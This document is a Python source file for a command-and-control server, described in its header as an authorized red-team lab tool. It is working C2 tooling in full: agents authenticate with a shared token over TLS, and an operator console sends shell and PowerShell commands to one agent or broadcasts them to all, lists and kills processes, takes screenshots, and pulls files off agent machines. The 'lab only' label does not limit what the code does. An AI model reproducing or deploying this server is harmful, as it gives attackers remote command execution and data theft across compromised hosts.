#!/usr/bin/env python3
"""
c2_server.py — Advanced authorized Red Team lab C2 server
Strictly for authorized internal lab testing only.

Features: TLS tunnel, multi-agent sessions, length-prefixed JSON framing,
chunked file transfer, sysinfo/pslist/kill/screenshot, audit logging.
No AV evasion, no credential dumping, no lateral movement, no keylogging.
"""

from __future__ import annotations

import argparse
import base64
import hashlib
import json
import logging
import os
import socket
import ssl
import struct
import sys
import threading
import time
import uuid
from dataclasses import dataclass, field
from datetime import datetime, timezone
from pathlib import Path
from typing import Dict, List, Optional, Tuple

CONFIG_PATH = Path(os.environ.get("C2_CONFIG", "config.json"))
DEFAULTS = {
    "host": "0.0.0.0",
    "port": 4443,
    "secret": "lab-secret-change-me-immediately",
    "tls": {"enabled": True, "cert_file": "lab_cert.pem", "key_file": "lab_key.pem", "verify_agent": False},
    "timeouts": {"command_seconds": 120, "heartbeat_seconds": 30, "auth_seconds": 15},
    "chunk_size": 65536,
    "features": {"file_transfer": True, "screenshot": True, "persist": False},
}

def load_config(path: Path) -> dict:
    cfg = json.loads(json.dumps(DEFAULTS))
    if path.is_file():
        with open(path, "r", encoding="utf-8") as f:
            user = json.load(f)
        for k, v in user.items():
            if isinstance(v, dict) and isinstance(cfg.get(k), dict):
                cfg[k].update(v)
            else:
                cfg[k] = v
    return cfg

LOG_FILE = "c2_audit.log"
logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s | %(levelname)s | %(message)s",
    datefmt="%Y-%m-%d %H:%M:%S",
    handlers=[
        logging.FileHandler(LOG_FILE, encoding="utf-8"),
        logging.StreamHandler(sys.stdout),
    ],
)
log = logging.getLogger("c2_server")

def sha256_hex(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()

def hmac_compare(a: str, b: str) -> bool:
    if len(a) != len(b):
        return False
    result = 0
    for x, y in zip(a.encode(), b.encode()):
        result |= x ^ y
    return result == 0

HEADER_LEN = 4
MAX_FRAME = 32 * 1024 * 1024

def send_frame(sock: socket.socket, obj: dict) -> None:
    body = json.dumps(obj, ensure_ascii=False, separators=(",", ":")).encode("utf-8")
    if len(body) > MAX_FRAME:
        raise ValueError(f"frame too large: {len(body)}")
    sock.sendall(struct.pack(">I", len(body)) + body)

def recv_exact(sock: socket.socket, n: int) -> bytes:
    buf = b""
    while len(buf) < n:
        chunk = sock.recv(n - len(buf))
        if not chunk:
            raise ConnectionError("peer closed")
        buf += chunk
    return buf

def recv_frame(sock: socket.socket) -> dict:
    header = recv_exact(sock, HEADER_LEN)
    length = struct.unpack(">I", header)[0]
    if length > MAX_FRAME:
        raise ValueError(f"frame too large: {length}")
    body = recv_exact(sock, length)
    return json.loads(body.decode("utf-8"))

@dataclass
class AgentSession:
    agent_id: str
    ip: str
    hostname: str
    sock: socket.socket
    last_seen: float = field(default_factory=time.time)
    status: str = "online"
    lock: threading.Lock = field(default_factory=threading.Lock)
    command_queue: List[dict] = field(default_factory=list)
    current_cmd: Optional[dict] = None

class C2Server:
    def __init__(self, cfg: dict):
        self.cfg = cfg
        self.host = cfg["host"]
        self.port = int(cfg["port"])
        self.secret = cfg["secret"]
        self.tls_cfg = cfg.get("tls", {})
        self.timeouts = cfg.get("timeouts", {})
        self.chunk_size = int(cfg.get("chunk_size", 65536))
        self.features = cfg.get("features", {})
        self.agents: Dict[str, AgentSession] = {}
        self.agents_lock = threading.Lock()
        self.running = True
        self.selected: Optional[str] = None
        self.downloads_dir = Path("downloads")
        self.downloads_dir.mkdir(exist_ok=True)

    def start(self):
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        sock.bind((self.host, self.port))
        sock.listen(16)
        sock.settimeout(1.0)

        if self.tls_cfg.get("enabled", True):
            ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
            cert = self.tls_cfg.get("cert_file", "lab_cert.pem")
            key = self.tls_cfg.get("key_file", "lab_key.pem")
            if not Path(cert).is_file() or not Path(key).is_file():
                log.error("TLS enabled but cert/key missing. Run gen_lab_cert.py first.")
                return
            ctx.load_cert_chain(cert, key)
            sock = ctx.wrap_socket(sock, server_side=True)
            log.info("TLS enabled")

        log.info(f"Listening on {self.host}:{self.port}")
        threading.Thread(target=self._heartbeat_loop, daemon=True).start()
        threading.Thread(target=self._console, daemon=True).start()

        while self.running:
            try:
                client, addr = sock.accept()
                threading.Thread(target=self._handle_client, args=(client, addr), daemon=True).start()
            except socket.timeout:
                continue
            except Exception as e:
                log.error(f"accept error: {e}")

    def _handle_client(self, sock: socket.socket, addr: Tuple[str, int]):
        peer = f"{addr[0]}:{addr[1]}"
        try:
            sock.settimeout(self.timeouts.get("auth_seconds", 15))
            auth = recv_frame(sock)
            if auth.get("type") != "auth":
                send_frame(sock, {"type": "auth_fail", "reason": "expected auth"})
                sock.close()
                return
            token = auth.get("token", "")
            if not hmac_compare(token, self.secret):
                send_frame(sock, {"type": "auth_fail", "reason": "bad token"})
                sock.close()
                return
            agent_id = auth.get("agent_id") or uuid.uuid4().hex[:8]
            hostname = auth.get("hostname", "unknown")
            session = AgentSession(agent_id=agent_id, ip=addr[0], hostname=hostname, sock=sock)
            with self.agents_lock:
                self.agents[agent_id] = session
            send_frame(sock, {"type": "auth_ok", "agent_id": agent_id})
            log.info(f"agent {agent_id} online from {peer} ({hostname})")
            sock.settimeout(None)
            self._agent_loop(session)
        except Exception as e:
            log.error(f"client {peer} error: {e}")
        finally:
            with self.agents_lock:
                if "session" in locals() and session.agent_id in self.agents:
                    self.agents[session.agent_id].status = "offline"
                    del self.agents[session.agent_id]
            try:
                sock.close()
            except Exception:
                pass

    def _agent_loop(self, session: AgentSession):
        while self.running and session.status == "online":
            try:
                session.sock.settimeout(5.0)
                try:
                    frame = recv_frame(session.sock)
                    session.last_seen = time.time()
                    self._handle_agent_frame(session, frame)
                except socket.timeout:
                    continue
            except Exception as e:
                log.warning(f"agent {session.agent_id} loop end: {e}")
                break
        session.status = "offline"

    def _handle_agent_frame(self, session: AgentSession, frame: dict):
        ftype = frame.get("type")
        if ftype == "pong":
            return
        if ftype == "result":
            self._log_result(session, frame)
            print(f"\n[{session.agent_id}] exit={frame.get('exit_code')} size={frame.get('size')}")
            out = frame.get("output", "")
            if out:
                print(out[:4000])
            if frame.get("file_b64"):
                self._save_download(session, frame)
        elif ftype == "error":
            log.error(f"agent {session.agent_id} error: {frame.get('message')}")

    def _log_result(self, session: AgentSession, frame: dict):
        cmd = frame.get("cmd", "")
        out = frame.get("output", "") or ""
        size = len(out.encode())
        h = sha256_hex(out.encode())[:16]
        log.info(
            f"agent={session.agent_id} ip={session.ip} cmd={cmd!r} exit={frame.get('exit_code')} size={size} hash={h}"
        )

    def _save_download(self, session: AgentSession, frame: dict):
        name = frame.get("filename", "download.bin")
        data = base64.b64decode(frame.get("file_b64", ""))
        path = self.downloads_dir / f"{session.agent_id}_{name}"
        path.write_bytes(data)
        log.info(f"saved download {path} ({len(data)} bytes)")
        print(f"saved -> {path}")

    def _heartbeat_loop(self):
        interval = self.timeouts.get("heartbeat_seconds", 30)
        while self.running:
            time.sleep(interval)
            now = time.time()
            with self.agents_lock:
                dead = []
                for aid, sess in list(self.agents.items()):
                    if now - sess.last_seen > interval * 3:
                        dead.append(aid)
                        continue
                    try:
                        with sess.lock:
                            send_frame(sess.sock, {"type": "ping"})
                    except Exception:
                        dead.append(aid)
                for aid in dead:
                    if aid in self.agents:
                        self.agents[aid].status = "offline"
                        try:
                            self.agents[aid].sock.close()
                        except Exception:
                            pass
                        del self.agents[aid]
                        log.info(f"agent {aid} removed (timeout)")

    def _console(self):
        print("c2[-]> type 'help' for commands")
        while self.running:
            try:
                prompt = f"c2[{self.selected or '-'}]> "
                line = input(prompt).strip()
                if not line:
                    continue
                self._dispatch(line)
            except (EOFError, KeyboardInterrupt):
                self.running = False
                break

    def _dispatch(self, line: str):
        parts = line.split(maxsplit=1)
        cmd = parts[0].lower()
        arg = parts[1] if len(parts) > 1 else ""
        if cmd == "help":
            print("agents | use <id> | broadcast <cmd> | cmd <c> | ps <c> | sysinfo | pslist | kill <pid> | upload <local> <remote> | download <remote> | screenshot | exit")
        elif cmd == "agents":
            with self.agents_lock:
                for aid, s in self.agents.items():
                    print(f"  {aid}  {s.ip}  {s.hostname}  {s.status}  last={int(time.time()-s.last_seen)}s")
        elif cmd == "use":
            with self.agents_lock:
                if arg in self.agents:
                    self.selected = arg
                    print(f"selected {arg}")
                else:
                    print("unknown agent")
        elif cmd == "broadcast":
            self._send_to_all({"type": "exec", "mode": "cmd", "cmd": arg, "timeout": self.timeouts.get("command_seconds", 120)})
        elif cmd in ("cmd", "ps", "sysinfo", "pslist", "kill", "screenshot"):
            self._send_exec(cmd, arg)
        elif cmd == "upload":
            self._do_upload(arg)
        elif cmd == "download":
            self._do_download(arg)
        elif cmd == "exit":
            self.running = False
        else:
            print("unknown")

    def _send_exec(self, mode: str, arg: str):
        if not self.selected:
            print("no agent selected")
            return
        payload = {"type": "exec", "mode": mode, "cmd": arg, "timeout": self.timeouts.get("command_seconds", 120)}
        self._send_to(self.selected, payload)

    def _do_upload(self, arg: str):
        if not self.features.get("file_transfer", True):
            print("file_transfer disabled")
            return
        if not self.selected:
            print("no agent selected")
            return
        try:
            local, remote = arg.split(maxsplit=1)
        except ValueError:
            print("usage: upload <local> <remote>")
            return
        p = Path(local)
        if not p.is_file():
            print("local file missing")
            return
        data = p.read_bytes()
        total = (len(data) + self.chunk_size - 1) // self.chunk_size or 1
        for i in range(total):
            chunk = data[i*self.chunk_size:(i+1)*self.chunk_size]
            frame = {
                "type": "upload",
                "filename": remote,
                "seq": i,
                "total": total,
                "chunk_b64": base64.b64encode(chunk).decode(),
                "done": i == total - 1,
            }
            self._send_to(self.selected, frame)
        print(f"upload queued ({len(data)} bytes)")

    def _do_download(self, remote: str):
        if not self.features.get("file_transfer", True):
            print("file_transfer disabled")
            return
        if not self.selected:
            print("no agent selected")
            return
        self._send_to(self.selected, {"type": "download", "path": remote})

    def _send_to(self, agent_id: str, frame: dict):
        with self.agents_lock:
            sess = self.agents.get(agent_id)
            if not sess or sess.status != "online":
                print("agent offline")
                return
            try:
                with sess.lock:
                    send_frame(sess.sock, frame)
            except Exception as e:
                print(f"send failed: {e}")

    def _send_to_all(self, frame: dict):
        with self.agents_lock:
            for aid, sess in list(self.agents.items()):
                if sess.status == "online":
                    try:
                        with sess.lock:
                            send_frame(sess.sock, frame)
                    except Exception:
                        pass

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--config", default=str(CONFIG_PATH))
    ap.add_argument("--host")
    ap.add_argument("--port", type=int)
    ap.add_argument("--token")
    args = ap.parse_args()
    cfg = load_config(Path(args.config))
    if args.host:
        cfg["host"] = args.host
    if args.port:
        cfg["port"] = args.port
    if args.token:
        cfg["secret"] = args.token
    server = C2Server(cfg)
    try:
        server.start()
    except KeyboardInterrupt:
        log.info("shutting down")

if __name__ == "__main__":
    main()
